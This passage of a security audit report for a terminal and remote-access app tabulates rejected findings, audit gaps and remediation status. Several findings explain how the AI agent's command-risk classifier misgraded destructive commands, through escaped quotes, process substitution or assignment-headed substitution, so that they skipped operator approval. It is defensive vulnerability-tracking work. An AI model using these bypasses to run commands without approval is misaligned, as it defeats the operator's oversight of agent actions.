| X-270951a12b | `app_file_transfer.go:786` | SftpOpenWithSystem launches a remote-named temp file through the OS handler with no extension or content restriction | 已驳回 | The absence of a binary/extension restriction is written into the code as intended behaviour ('so doc/xlsx-style files can be edited with the application the user picks'), the temp copy is written 0600 inside a 0700 per-session dir, and on Windows the flow is an operator app picker; the outcome therefore turns only on the operator's own mime association, which the operator can reach equally by downloading and double-clicking the file, so no control this code owes is missing and the attacker gains nothing it did not already have. |
| X-2450b1c89f | `backend/packetcap/engine.go:52` | The capture engine emits every packet to the renderer with no backend cap and never reads MaxPackets | 已驳回 | The engine's own contract states in writing that it deliberately does not self-limit at MaxPackets and that the caller caps its own display buffer, and the caller does exactly that (MAX_BUFFER = 5000 with splice truncation), so retained packets are bounded by count and per-packet bytes by the frame size; the claim that renderer memory grows 'without bound' is therefore false and the behaviour is the documented design (only the stale manager.go field comment promises otherwise). |
| X-c978f42ec4 | `backend/database/provider_mysql.go:171` | A __proto__ primary-key column produces an empty predicate and the providers delete every row | 非安全问题 | The missing empty-predicate guard is real (DeleteRow only appends WHERE when whereParts is non-empty, and DBQueryEditor's `where[pk] = row[pk]` with pk="__proto__" creates no own property, so the map serialises to {}), but the only party that can put that column name in the metadata is the database server whose own table the statement then empties, so it gains nothing it cannot already do; the realistic harm is an accidental mass delete performed by the operator, not an attack. |
| X-4bf4d708e6 | `app.go:3056` | Renderer-persisted SftpDialogDir is stat'ed as a dialog start directory, so a UNC value makes the backend authenticate to an attacker-chosen SMB host | 已驳回 | expandDialogDir only checks IsAbs and IsDir before os.Stat (app.go:3045-3059), but the same party gets the same UNC stat through SftpListLocal, which the design deliberately leaves unrestricted for browsing (app_file_transfer.go:121-141 with N2 in the threat model), so this sink adds nothing; the deciding claim about implicit NTLM for a UNC stat is also outside this repository. |
| X-9d7b686ce5 | `frontend/src/services/agent.ts:638` | External MCP tool approval prompt shows only the first 600 characters of the arguments while the full argument set is executed | 已驳回 | The premise that the operator reviews only the 600-character string is wrong: the pending command is rendered inside the same assistant message, whose tool-call IN box prints formatToolBody(tc), i.e. JSON.stringify(args, null, 2) for any non-built-in tool name, so the executed argument object is displayed in full; the preview also ends with an explicit '+N chars' marker that discloses the shortening. |
| X-97df1f3681 | `scripts/check-fork-advisories.py:46` | Fork advisory scan queries the require version instead of the fork's real upstream baseline, so the compiled fork version is never checked | 已驳回 | The behave-iour is documented and intended: docs/dev/go-fork-baselines.md:21-26 names exactly the two affected forks, says the script queries the require version and may miss them, and mandates a separate OSV query on the fork baseline at each upgrade; the finding shows no use that breaks that procedure. |
| X-74e3fdc630 | `app_container.go:228` | A renderer-written k8s connection record turns any local file into a full grant (read, overwrite, launch) for every raw file binding | 已驳回 | grantKubeconfigPath does add an exact-file grant from a renderer-writable connection record (app_container.go:228), but the named attacker already reaches the same files with a design-given path (local shell session + SessionWrite, ungated on desktop), and the stored-connection trust is the documented, test-pinned model, so the defect adds no capability; a narrow, non-exploitable hardening note remains: the grant is not purpose-bound to the kubeconfig read. |
| X-3a53588eb6 | `app.go:1423` | Secret restore treats a locked or unreadable store as "no secret" and Save writes the blanked list back, destroying every stored credential | 已驳回 | The wielding party can already destroy every stored secret through the designed ResetCredentials path (app.go:3845 -> store.ClearAllSecretFields), so the swallowed load error adds no capability; the residual harm is self-inflicted data loss (an ordinary save while locked blanks the fields, and an empty value is never encrypted, which is why the write even succeeds), not an attacker gain. |
| X-ab36585eae | `frontend/src/components/localsrv/LocalServices.vue:260` | S3-compatible listener starts unauthenticated by default and publishes the chosen directory read/write/delete to every LAN peer | 已驳回 | Both-empty is an explicitly supported, written-down mode (backend/localsrv/s3.go:34-43 with the "documented anonymous mode accepted by --no-sign-request clients" comment, and frontend/src/i18n/locales/en.json:2454 in the shipped hint), it only runs after the operator's explicit start with a chosen directory, and the same package already offers unauthenticated LAN publication, so a LAN peer's read/write/delete grant is the operator's design choice and not the defect's gain; the residual issue is only that the hint does not spell out "anyone on the LAN". |
| X-257d264e23 | `backend/credentials/store.go:246` | After a credential reset, Unlock accepts any password and re-arms the vault under a key no metadata vouches for | 非安全问题 | Unlock really does accept any password while credentials.meta is absent — verifyKey returns nil for a nil meta and the data scan finds no ciphertext — but the reset has destroyed every secret, so nothing is protected by the unchecked key; what is left is a robustness/data-loss bug for the operator's own vault (later saves under a key no meta records), not a disclosure or privilege gain. |
| X-5539bd68e2 | `backend/store/legacy_migrate.go:87` | The legacy key backfill re-runs on every start and restores an ai-model keychain key into a model whose apiKey is empty, so a model key the operator removed com | 已驳回 | The premise that the backfill re-runs on every start is wrong: both MigrateLegacyKeychainToInPlace calls sit inside `if upgrade`, and that branch writes a bootstrap pointer first, so later boots take the AutoUnlock path instead; the retained ai-model entry is also a documented rollback-safety choice, and the only value restored is the operator's own key. |
| X-31888b6bd4 | `backend/session/manager.go:156` | CloseSession racing a Connect leaves a registered session-proxy token and a live proxy that no session owns | 已驳回 | The delete-then-Disconnect in Close does race a Connect that later publishes the proxy and registers its token, but the party left holding the orphan is the party that asked to close and could have kept the session open; the residue is one listener and goroutine inside that principal's own process, where session creation is already uncapped. |
| X-e50adcdfc7 | `app_terminal.go:1552` | A DisableSessionOutputLog that runs between the logger insert and the writer install leaves a live session log that the API reports as disabled | 非安全问题 | The race is real — the panelLogs entry is stored and the lock released, Disable's logger.Disable() is a no-op while no file is open, and Enable then opens the file and installs the writer — but the outcome is a stale logging state for the operator's own panel with no gain to any other party. |
| X-9f9ebd4478 | `backend/session/output_log.go:577` | OutputLogger.Disable closes whatever file is current after re-acquiring the mutex, so an Enable that lands in its unlocked window has its new log closed | 非安全问题 | The code claim is accurate — Disable drops l.mu to join the flush goroutine and then Sync/Close/l.file=nil whatever l.file now holds (output_log.go:577-579), and nothing captures the file it decided to close or re-checks it after re-locking — but no party other than the log's own owner/renderer can supply the racing Enable, and that party can produce the same empty log by simply not enabling it, so there is no security gain; the loss of the session log and the leaked flushLoop goroutine stay in the requester's own data. |
| X-20179078c4 | `backend/session/rdp_session.go:320` | RDP loopback proxy relays client WebSocket frames with no read limit, so one message allocates what the client declares | 已驳回 | The missing SetReadLimit is real (rdp_session.go:320 and :437 read messages with no limit, while spice_proxy.go:117 sets 16 MiB), but the only party that can reach the upgraded connection is the session's own client, which in the desktop build already holds QuitApp (app.go:3410) and in the server build owns a per-user worker (cmd/uniterm-gateway/main.go:583), so the defect adds nothing it does not already have. |
| X-ae1a9703cf | `backend/session/vnc_proxy.go:227` | VNC loopback proxy relays client WebSocket frames with no read limit, unlike its SPICE sibling | 已驳回 | The absent read limit at vnc_proxy.go:227 is real and differs from the SPICE sibling (spice_proxy.go:117), but no untrusted party can supply the framed message: only the session's own client holds the random token, and that client already has QuitApp in the desktop build and only its own per-user worker in the server build. |
| X-24c6b15831 | `frontend/src/services/k8sClient.ts:64` | Watch listeners are registered only after the start call resolves, so events in that window are dropped | 非安全问题 | The ordering defect is real — k8sClient.ts:64 awaits K8sStartWatch before Events.On at :67-68, and @wailsio/runtime events.js:32-36 returns early when no listener exists — but its only effect is the operator's own view staying at its list snapshot (k8sStore.ts:131 passes no onEnd, and the handle is stopped on unsubscribe), an outcome the cluster API can already cause by withholding events, so no principal's data or authority is reached. |
| X-15f519d877 | `app.go:1490` | Store-resolved connection secret (login password, ES API key, key passphrase) is offered to a host the renderer names, not the stored connection's host | 已驳回 | The destination-binding gap is real (fillStoredSecrets copies only the secret fields and keeps the caller's Host/Port, app.go:1481-1508), but the same party already obtains the same plaintext secrets from the same store through the documented per-ID resolve path (THREAT-MODEL S9-I4, G1) and can send them to a host it names with an inline credential, so the defect adds no capability; the finding's premise that a script 'can only hold connection IDs' is false. |

---

## 8. 审计缺口与已知限制

诚实披露，便于 owner 判断覆盖度：

1. **结论是模型产出的源码主张**。二次核查也是模型；动手前先读被引用那一行的代码。
2. **`frontend/pnpm-lock.yaml` 未读出包**：lockfileVersion 9.0 解析失败，该锁文件的依赖版本未纳入 OSV 检查（其它 3 个锁文件已检查：543 个包 / 17 条公告，全部判 `no-defect`，均为 dev 或构建期依赖）。
3. **3 条发现的次要路径引用无效**（主定位行均正确，按主定位修即可）：
   - `backend/store/store.go:180-188` — 该文件不存在（相关实现实际在 `backend/store/filestore.go` / `connection_store.go`）；
   - `frontend/src/services/terminalRecorder.ts:246-281` — 该文件仅 274 行；
   - `rfb.js:3003-3007` — 属第三方依赖（noVNC），不在本仓库。
4. **依赖源码只读了本地缓存**：round 2 的 context 是 `GOROOT/src`、`GOMODCACHE`、`frontend/node_modules`。没有联网拉取任何依赖源码。
5. **审查方未读取的路由/服务**：`backend/localsrv/http.go`、`backend/importer/crypto.go`、`backend/webproxy/`、`backend/recorder/`、`backend/packetcap/`、`backend/netscan/`、`backend/firewall/`、`backend/ai/mcpclient/` 在威胁模型起草时未通读（后续 pass 有部分覆盖）。
6. **11 个大文件未纳入单元审查**：`frontend/src/i18n/locales/*.json`（纯翻译字符串，非授权 schema，判定无需覆盖）。
7. **工作区有未提交改动**：审查时 `go.mod`、`go.sum`、`frontend/package-lock.json` 处于修改状态；结论基于工作区内容。

---

## 9. 状态跟踪表

状态取值：`未开始` / `进行中` / `已修复` / `有意不修`（需在「备注」写明理由并由 owner 确认）。

| ID | 等级 | 位置 | 一句话 | 状态 | 提交 | 备注 |
|---|---|---|---|---|---|---|
| F-a855a55dde | 高 | `app_ai.go:230` | Stored model API key is sent to a base URL chosen by the caller, not to the stored model's endpoint | 已修复 | 9d8af427 | store密钥绑定存储端点 |
| X-e4389d07cb | 高 | `app_ai.go:3146` | Android frame bridge calls ListMCPClients, which hands the vault-decrypted external-MCP bearer tokens and env keys to the page | 已修复 | 9d8af427 | 同上(Android帧桥) |
| X-39e51c9820 | 高 | `app_database.go:310` | Android frame bridge reaches DBPreviewCSV and DumpTableToFile, which skip the file grant, so a hostile page reads, creates and truncates any local file | 已修复 | 2437302e | 四个原始路径绑定加requireDesktopFileGrant |
| X-4aac9dd624 | 高 | `app_file_transfer.go:75` | SftpRetryTransfer re-runs a renderer-supplied transfer spec with no local grant or traversal check | 已修复 | 2437302e | retry前校验spec.LocalPath |
| F-7410870c7c | 高 | `app_file_transfer.go:417` | SftpGet and SftpPut touch any local path without the local-pane grant check | 已修复 | 2437302e | SftpGet/Put加grant校验 |
| X-da7acba88d | 高 | `app_file_transfer.go:511` | A renderer-created local-file session turns the remote-path file bindings (SftpGetContent, SftpPutContent, SftpRemove, SftpRename, SftpChmod, SftpMakeDir, SftpC | 已修复 | 2437302e | 本地后备会话远程路径也走grant |
| X-0ae4928d1a | 高 | `app.go:2539` | Sync reload broadcasts store:settings:changed and store:ai:changed with plaintext model API keys to the renderer | 已修复 | 9d8af427 | 同步广播前mask模型密钥 |
| X-98db05c1d6 | 高 | `backend/ai/mcp/risk.go:95` | Backend risk splitter treats a backslash-escaped quote as a quoted span, so a command behind `;` grades read and runs with no approval dialog | 已修复 | 4c27f45f | splitSegments跳过反斜杠转义 |
| X-1a2393a77a | 高 | `backend/ai/mcp/risk.go:131` | MCP command classifier returns read for an assignment-headed segment before classifying the substitution it carries, so an agent's destructive command runs with | 已修复 | 4c27f45f | 嵌套先于赋值早返回 |
| F-4cd891f614 | 高 | `backend/ai/mcp/risk.go:221` | Read-class allowlist uses an exact-name deny-list of write options, so attached and uncovered write/exec options still grade `read` | 已修复 | 4c27f45f | 粘连短选项+补选项表 |
| F-24dba3d6b2 | 高 | `backend/ai/mcp/risk.go:475` | Process substitution `<(...)` / `>(...)` is not extracted, so an arbitrary command inside it is graded `read` and runs with no approval dialog | 已修复 | 4c27f45f | 提取进程替换 |
| F-6fbf48f20b | 高 | `backend/importer/nyaterm.go:182` | NyaTerm importer stores the export's ShellPath and ShellArgs, which run on the operator's machine when the imported local connection is opened | 已修复 | a14898c3 | NyaTerm不再复制ShellPath |
| F-862ab48a0d | 高 | `backend/importer/sanitize.go:16` | Imported connections keep ShellPath/ShellArgs, so a crafted .utm runs a local command when the connection is opened | 已修复 | a14898c3 | 清空ShellPath/Args/Cwd |
| F-8b6d0ac0c1 | 高 | `backend/session/rdp_session.go:725` | RDP over a jump host checks the certificate pin under the rewritten 127.0.0.1 address, so pinning is skipped and CredSSP binds to an attacker's key | 已修复 | d151cbaf | pin/SNI改用隧道前目标 |
| X-f5cf4e49b8 | 高 | `backend/sync/sync_service.go:226` | Sync target can be repointed through SyncSaveConfig, and the stored sync remote secret is then sent to the new host | 已修复 | b36d5714 | 目标字段write-once+requireUnlocked |
| F-30117ec765 | 高 | `backend/webproxy/webproxy.go:666` | Rewritten appliance cookies become host-only for 127.0.0.1 and are sent to every other web-tab target | 已修复 | c984c413 | 每个代理独占127.0.0.x地址 |
| F-d59378343d | 高 | `build/android/app/src/main/java/com/wails/app/MainActivity.java:301` | JavaScript native bridge is attached to the WebView for every frame, so a cross-origin frame in the webview gets the whole Go binding surface | 未开始 | | |
| X-0484996c73 | 高 | `cmd/uniterm-gateway/main.go:580` | All tenant workers share the container loopback and only /api/web carries a token, so a tenant-controlled outbound request reaches another tenant's unauthentica | 已修复 | 943bc8f1 | server构建拒绝环回会话/扫描目标 |
| X-f0985f8e82 | 高 | `cmd/uniterm-gateway/main.go:712` | Gateway accepts any listener on the port it reserved as the tenant's worker | 已修复 | 943bc8f1 | 环回不可达(仍依赖网关隔离) |
| X-d5c86588e8 | 高 | `cmd/uniterm-gateway/main.go:1420` | A deleted tenant's session token authenticates as the account that is later created with the same username | 已修复 | 9d1037e4 | 建号即打失效戳 |
| F-5c96265669 | 高 | `frontend/src/components/RDPTabContent.vue:769` | Silent automatic downgrade to unencrypted Standard RDP Security after a server-controlled negotiation failure | 已修复 | 6bbe9db0 | 取消自动降级到Standard RDP Security |
| X-bbe895fbef | 高 | `frontend/src/services/agent.ts:329` | Process substitution in a read-graded command is never classified, so the embedded command runs with no approval dialog | 已修复 | 4c27f45f | 前端同名修复 |
| F-d5876fc4b9 | 高 | `frontend/src/services/agent.ts:493` | Risk classifier grades an assignment-headed command substitution as read, so a destructive command skips the approval dialog | 已修复 | 4c27f45f | 前端同名修复 |
| X-e43059a017 | 高 | `server_web_extension.go:255` | Per-worker token guards only /api/web, so one tenant can drive another tenant's loopback Wails binding server | 进行中 | efe90777 | 资产/绑定链已加token；/health /wails/events /wails/stream/ws 在Wails自身mux，需fork钩子 |
| F-bedcaeaed2 | 中 | `app_ai.go:970` | Streamed model output is accumulated with no total size bound in the three SSE parsers | 已修复 | 73029112 | 流式响应64MiB上限 |
| X-972c19f081 | 中 | `app_ai.go:3148` | ListMCPClients returns decrypted MCP server headers and env values (bearer tokens, API keys) to the renderer | 已修复 | 9d8af427 | MCP headers/env脱敏+恢复 |
| X-cabd6fe302 | 中 | `app_remote_desktop.go:146` | RDP clipboard file transfer accepts remote-declared sizes with no aggregate byte budget or disk check | 未开始 | | |
| X-2475a87f4a | 中 | `app_service_options_server.go:38` | Server-build worker binds every policy-allowed App method with no caller authentication; only the gateway authenticates | 未开始 | | |
| X-f739ddf6b6 | 中 | `app_tools.go:446` | Local-service bindings serve a renderer-chosen rootDir with no server-mode tenant confinement | 已修复 | 5e578b74 | rootDir同时走租户confine |
| F-cbc603d84a | 中 | `app.go:1401` | redactConnections leaves TOTP seeds and post-login scripts in every connection listing sent to the renderer | 已修复 | 9d8af427 | 脱敏TOTP/登录脚本+按需解析 |
| X-e5a605efa7 | 中 | `app.go:1432` | Save round-trip restores a stored key passphrase into the password slot after an auth-type switch, and password auth then transmits it to the server | 已修复 | 9b681dc8 | 回填按认证类型隔离 |
| X-1b5fc9825a | 中 | `app.go:1991` | Android frame bridge calls LoadTunnels, which returns the plaintext upstream-proxy and SOCKS passwords of every saved tunnel | 已修复 | 9d8af427 | 隧道凭据脱敏+恢复 |
| X-0eb4518add | 中 | `app.go:2884` | Renderer-chosen settings directory is re-granted to every file binding on the next LoadSettings | 已修复 | f6b8c43b | 同上 |
| X-12c4c50c90 | 中 | `app.go:2884` | SaveSettings then LoadSettings turns a renderer-chosen directory (a filesystem root included) into a grant for every raw file binding | 已修复 | f6b8c43b | 变更目录需dialog授权，否则不生效 |
| X-c634703768 | 中 | `backend/ai/mcp/tools_job.go:486` | uniterm_send_key hardcodes RiskWrite for the typed text, so a destructive command typed into a live shell skips the dialog under confirm_dangerous | 已修复 | 94609ffe | 按输入文本分级风险 |
| F-193e27bdb8 | 中 | `backend/ai/mcp/tools_job.go:540` | Cached background results are never reaped, so an agent token grows backend memory without bound | 已修复 | 5a61ec81 | 缓存上限+TTL回收 |
| F-daed4d7e51 | 中 | `backend/database/provider_gbase8s.go:687` | gbase8s provider runs every DDL statement and the table export with no deadline | 未开始 | | |
| F-5f7ff1ef97 | 中 | `backend/database/provider_sqlserver.go:50` | SQL Server DSN turns transport encryption off by default | 未开始 | | |
| F-dc1b74a9a6 | 中 | `backend/database/provider_sqlserver.go:1159` | SQL Server table export accumulates every server row in one in-memory string with no cap | 未开始 | | |
| F-bca3829ebc | 中 | `backend/database/provider_sqlserver.go:1261` | SQL Server export writes the server-supplied column name into the .sql text unescaped | 未开始 | | |
| F-e4fa437a2d | 中 | `backend/database/provider.go:45` | Export cap is applied only after the whole dump is built in memory, and the dm dump query has no deadline | 未开始 | | |
| X-2d51ce7e03 | 中 | `backend/firewall/firewalld.go:89` | firewalld adapter concatenates the caller-supplied protocol into the remote shell command, unlike the port it quotes | 已修复 | db82db57 | 同上 |
| F-cbcb19b24d | 中 | `backend/firewall/ufw.go:97` | PortRule.Protocol is interpolated unquoted into the remote shell command, so a caller-supplied protocol value runs arbitrary commands on the managed host | 已修复 | db82db57 | 协议白名单+shell引用 |
| F-de3987ea13 | 中 | `backend/importer/group.go:40` | groupPathFor has no cycle guard, so a .utm export whose group ParentId values form a loop hangs the import and grows memory without bound | 已修复 | a14898c3 | groupPathFor加visited集 |
| X-fd5d4ad9a7 | 中 | `backend/importer/sanitize.go:13` | An imported .utm connection keeps ftpSkipVerify and ftpEncryption, so an import silently disables FTPS certificate verification | 已修复 | a14898c3 | 清空各skipVerify(保留ftpEncryption) |
| X-e8128d2f8a | 中 | `backend/importer/sanitize.go:16` | Imported .utm connection keeps x11Forwarding, so opening it lends the operator's X display to the host the file chose | 已修复 | a14898c3 | 清空X11/agent转发 |
| F-c39e4fe8c5 | 中 | `backend/importer/xshell.go:41` | parseXshell decompresses every ZIP entry without a size or count limit | 已修复 | 23fe74b4 | 条目数/大小上限 |
| X-fdde44177a | 中 | `backend/k8s/exec.go:41` | The Kubernetes exec WebSocket has no read limit, so one frame from the cluster API is buffered whole | 已修复 | 73029112 | WS帧4MiB读限 |
| F-da7ba6986d | 中 | `backend/k8s/exec.go:159` | Pod exec stdout is accumulated without a byte cap and the completion marker is re-scanned over the whole buffer on every frame | 已修复 | 73029112 | exec输出8MiB上限 |
| F-403899c087 | 中 | `backend/localsrv/ftp.go:153` | FTP control connection reads an unbounded command line and spawns an unbounded number of connection goroutines | 已修复 | 980b265c | 控制行上限+连接数上限 |
| X-90e38d8084 | 中 | `backend/localsrv/ftp.go:213` | FTP bounds failed passwords per control connection only, so a LAN peer can guess the shared credential without limit | 已修复 | 980b265c | 跨连接per-peer失败计数 |
| F-8b5516ec09 | 中 | `backend/localsrv/ftp.go:486` | FTP extended passive data listener binds every interface and accepts any peer | 已修复 | 980b265c | 数据连接必须来自控制连接对端 |
| X-61bd2c6f6b | 中 | `backend/localsrv/s3auth.go:106` | S3 SigV4 verification never hashes the received body, so one captured signature authorises a different body | 已修复 | 980b265c | 校验请求体SHA256 |
| X-eeddbcf25c | 中 | `backend/localsrv/telnet.go:124` | Telnet password gate counts failures per connection only, so a LAN peer can guess the shell password without limit | 已修复 | 980b265c | 跨连接per-peer失败计数 |
| F-7a563b2805 | 中 | `backend/localsrv/telnet.go:356` | Telnet password prompt reads with no deadline, no length cap and no server-shutdown check | 已修复 | 980b265c | 行上限+密码读超时 |
| F-a6c6784bf0 | 中 | `backend/localsrv/tftp.go:110` | TFTP starts one goroutine, one UDP socket and one file per request with no concurrency limit | 已修复 | 980b265c | 并发传输上限32 |
| X-fbedf58863 | 中 | `backend/packetcap/capture_unix.go:21` | The in-process packet capture path decodes frames with no panic recovery, so one malformed frame kills the backend | 已修复 | 011ec958 | safeParseFrame兜底recover |
| F-d19df25af6 | 中 | `backend/packetcap/decode.go:495` | DHCP decode slices a fixed field out of a shorter payload, panicking the backend on one crafted UDP packet | 已修复 | 011ec958 | 各字段按实际长度守卫 |
| F-051225eff2 | 中 | `backend/packetcap/parse.go:126` | IPv4 total-length field smaller than the IHL makes ParseFrame slice out of range and kills the backend process | 已修复 | 011ec958 | total<IHL返回nil |
| F-e760864795 | 中 | `backend/packetcap/remote_capture.go:169` | Remote pcap record length is bounded only by a value the same remote stream supplies, so one record header allocates up to 4 GiB | 已修复 | 5a61ec81 | 单条记录256KiB上限 |
| F-0291969d19 | 中 | `backend/platform/mstsc_windows.go:43` | Imported RDP host, user and domain are written into the .rdp file unescaped, so an attacker-authored connection injects mstsc directives | 已修复 | 8e8df499 | .rdp值剥离CR/LF/NUL |
| F-ffb48b8dce | 中 | `backend/session/desktop_probe.go:447` | SPICE probe allocates a buffer sized by two attacker-supplied 32-bit cap counts | 已修复 | 562fe6c8 | cap word上限512 |
| F-17fe4bbaf9 | 中 | `backend/session/ftp_session.go:783` | FTPSession.GetContent materializes a remote file with no size cap and no read deadline | 已修复 | d1e43d26 | readAllCapped限流 |
| X-b0f4fed618 | 中 | `backend/session/hostkey.go:406` | Accepting a changed host key drops only the entry of the presented key type, so the superseded key of another type stays trusted | 已修复 | d151cbaf | 换键时清除该主机所有条目 |
| X-6b058e722f | 中 | `backend/session/hostkey.go:513` | Startup legacy known_hosts.json migration re-adds a host key the operator already replaced, so a superseded key authenticates silently after a restart | 已修复 | d151cbaf | 迁移跳过已有pin并改名 |
| X-96b5a628fd | 中 | `backend/session/local_admin_broker_windows.go:193` | Elevated broker starts cmd/PowerShell/bash without profile or AutoRun suppression, so user-writable startup files run as administrator | 已修复 | 45deaaf2 | 提权shell追加/profile抑制标志 |
| F-697b26a88b | 中 | `backend/session/mongodb_session.go:259` | MongoDB Find loads an unbounded number of documents into memory | 已修复 | edf51c2a | Find页大小上限5000 |
| F-fe832495af | 中 | `backend/session/monitor_session.go:651` | Monitor polls and hardware probes read the whole remote reply with no size cap and no local deadline | 未开始 | | |
| F-f108edcf34 | 中 | `backend/session/password_prompt.go:273` | screenLineTracker keeps the current terminal line with no size cap, so remote output grows it without bound | 已修复 | 562fe6c8 | 行缓冲上限4096+列钳制 |
| F-2d45d2cdf7 | 中 | `backend/session/rdp_pins.go:119` | RDP certificate pinning degrades to accept-anything when the pin file cannot be read or the new pin cannot be written | 已修复 | d151cbaf | pin文件IO失败改为fail-closed |
| F-bca904fb9b | 中 | `backend/session/redis_session.go:234` | Redis sentinel mode dials the master address the sentinel names and sends the operator's Redis password to it | 未开始 | | |
| F-aab692465e | 中 | `backend/session/redis_session.go:424` | parseScanReply panics on a SCAN reply whose second element is not an array | 已修复 | 011ec958 | 非数组返回error |
| F-c0149ad603 | 中 | `backend/session/s3_session.go:648` | S3 GetContent reads the whole object into memory with no size limit and no timeout | 已修复 | d1e43d26 | readAllCapped限流 |
| F-a5d771a93b | 中 | `backend/session/s3_session.go:913` | S3 listing accumulates every page of a hostile endpoint with no cap on keys or pages | 已修复 | edf51c2a | 分页500页/10万条上限 |
| F-7d3ffd8605 | 中 | `backend/session/scp_session.go:1203` | SCP recursive download size scan recurses on server-supplied names with no depth limit and no name check | 已修复 | 2defe303 | 深度64/20万条上限+名单检查 |
| F-8ef71d8ecf | 中 | `backend/session/scp_session.go:1494` | SCP content read buffers the server-declared size and keeps reading after the caller times out | 已修复 | 2defe303 | cappedBuffer限流 |
| F-54c69dcdb6 | 中 | `backend/session/sftp_session.go:270` | SFTP exec fallback skips login noise with an unbounded, deadline-free read | 已修复 | edf51c2a | 扫描上限256KiB+30s定时器 |
| F-b06b727edc | 中 | `backend/session/sftp_session.go:537` | SFTP connect reads remote /etc/passwd and /etc/group with no size bound | 已修复 | 562fe6c8 | 远程文本读取限4MiB |
| F-05b7a43870 | 中 | `backend/session/sftp_session.go:1023` | SFTP GetContent buffers a whole remote file in memory with no cap, unlike its local and WSL siblings | 已修复 | d1e43d26 | readAllCapped限流 |
| F-b718622fa8 | 中 | `backend/session/shell_integration.go:439` | sshRunCommand buffers remote stdout and stderr without a cap and keeps reading after the timeout | 已修复 | 562fe6c8 | cappedBuffer限流stdout/stderr |
| F-d16d79b237 | 中 | `backend/session/smb_session.go:310` | SMB GetContent reads the whole remote file into memory with no size limit | 已修复 | d1e43d26 | readAllCapped限流 |
| X-f7e3aaf050 | 中 | `backend/session/spice_session.go:45` | SPICE session sends the stored password over a channel with no authentication or TLS requirement | 未开始 | | |
| X-2aafffa301 | 中 | `backend/session/tunnel_forward.go:265` | Local SSH tunnel binds a non-loopback ListenHost with no exposure check, publishing the forwarded target to the LAN | 未开始 | | |
| F-de364745e1 | 中 | `backend/session/webdav_session.go:367` | WebDAV GetContent buffers the whole remote response with no size cap | 已修复 | d1e43d26 | 改ReadStream+限流 |
| X-7271fc1f88 | 中 | `backend/store/connection_store.go:266` | ResetCredentials leaves the plaintext login passwords in the connection store's password cache, so a wiped credential still authenticates | 已修复 | 9158d7f2 | 重置清缓存+锁定时不回缓存 |
| F-465d591734 | 中 | `backend/store/identity_store.go:78` | IdentityStore.Load never re-encrypts legacy plaintext identity secrets, unlike every sibling secret store | 已修复 | 9158d7f2 | Load时惰性重加密 |
| X-dc8d6e9216 | 中 | `backend/store/proxy_store.go:78` | ProxyStore.Load discards the DecryptResult, so legacy plaintext proxy passwords are never re-encrypted | 已修复 | 9158d7f2 | Load时惰性重加密 |
| F-3b54209ad7 | 中 | `backend/sync/crypto.go:191` | Hostile sync remote controls the format-version stamp that gates the legacy nil-AAD ciphertext fallback | 未开始 | | |
| F-3b38f0ad19 | 中 | `backend/sync/git.go:339` | No size bound on objects accepted from the sync git remote; blobs are inflated fully into memory before any password check | 未开始 | | |
| X-629d681344 | 中 | `backend/sync/snapshot_sync.go:98` | Snapshot sync silently adopts a replayed older remote snapshot, resurrecting deleted or rotated config | 未开始 | | |
| X-0e9891b53e | 中 | `backend/sync/webdav.go:66` | WebDAV sync fetch reads the whole remote body into memory with no size cap | 未开始 | | |
| F-9f045d1db5 | 中 | `backend/update/checker.go:444` | checksums.txt.sig URL is fetched without the release-host allow-list (SSRF from release metadata) | 已修复 | e9edc6a0 | sig URL走同一白名单 |
| X-f268af2008 | 中 | `backend/update/checker.go:449` | Signature-verified checksums are not bound to a release, so any earlier signed release can be replayed as the newest update and installed | 已修复 | e9edc6a0 | 下载前拒绝非更新版本(反降级) |
| X-91402d98f7 | 中 | `backend/webproxy/webproxy.go:161` | A proxied page can start an unbounded number of backend web proxies and SSH exit chains, one per forged popup message | 已修复 | c984c413 | 并发代理上限32 |
| F-34a48da383 | 中 | `backend/webproxy/webproxy.go:216` | Loopback web proxy forwards any local request into the tunnelled target: no per-listen token and no Host/Origin check | 未开始 | | |
| F-b85fc96ef2 | 中 | `build/android/app/src/main/AndroidManifest.xml:28` | Android backup includes the uniTerm data directory, so terminal recordings, connection metadata and known_hosts leave the app sandbox | 未开始 | | |
| X-c0df818650 | 中 | `build/android/app/src/main/java/com/wails/app/MainActivity.java:644` | Android frame bridge plus wails.saveDocument deletes and copies any file the app can reach, without the cache-dir check its sibling handler has | 未开始 | | |
| F-1683dbe1e6 | 中 | `cmd/uniterm-gateway/main.go:148` | No read or idle timeout on the gateway server, so an unauthenticated client can hold connections open indefinitely | 未开始 | | |
| X-ff7b574e43 | 中 | `cmd/uniterm-gateway/main.go:251` | Gateway state-changing /api/auth routes have no Origin/Referer check; the map's csrf_origin line is the SameSite=Lax attribute | 未开始 | | |
| F-2cc46fe0a5 | 中 | `cmd/uniterm-gateway/main.go:1123` | Per-account login lockout is wiped by username-spray, so password guessing is unbounded | 未开始 | | |
| F-dd2aab87d8 | 中 | `cmd/uniterm-gateway/main.go:1145` | Gateway auth routes accept any Origin, so a cross-site form can sign a victim into the attacker's account | 未开始 | | |
| X-396a1e8b9b | 中 | `cmd/uniterm-gateway/main.go:1226` | Logout never revokes the session token, and the same token is also accepted as a Bearer credential | 已修复 | 9d1037e4 | 登出撤销sid+Bearer同样生效 |
| X-e18a298a09 | 中 | `cmd/uniterm-gateway/main.go:1226` | Logout only clears the browser cookie; the session token, its worker and its per-worker token stay valid until the 24 h expiry | 已修复 | 9d1037e4 | 同上 |
| F-c949d245b3 | 中 | `cmd/uniterm-gateway/main.go:1288` | Password change holds the global users mutex across bcrypt and a 60 s worker call, stalling every tenant's authentication | 未开始 | | |
| X-bf4250b700 | 中 | `cmd/uniterm-gateway/main.go:1291` | The change-password route verifies the account password with no attempt counter, so a stolen session can be escalated to the vault master password by unlimited | 未开始 | | |
| X-83de02c548 | 中 | `cmd/uniterm-gateway/main.go:1386` | Deleted account's session token is accepted again once an admin re-creates the same username, minting a worker and its per-worker tokens for a removed principal | 已修复 | 9d1037e4 | 同上 |
| X-ad580d3cfb | 中 | `cmd/uniterm-gateway/main.go:1417` | Cached login password of a deleted tenant is never cleared, so a re-created account's worker unlocks the deleted tenant's credential vault | 已修复 | 9d1037e4 | 删号清缓存密码 |
| F-8d23f810e1 | 中 | `deeplink.go:105` | uniterm://open deep link starts a saved connection with no operator confirmation | 未开始 | | |
| F-62299e48e8 | 中 | `frontend/src/App.vue:1141` | `uniterm://open` deep link dials a saved connection (and its automation) with no operator confirmation | 未开始 | | |
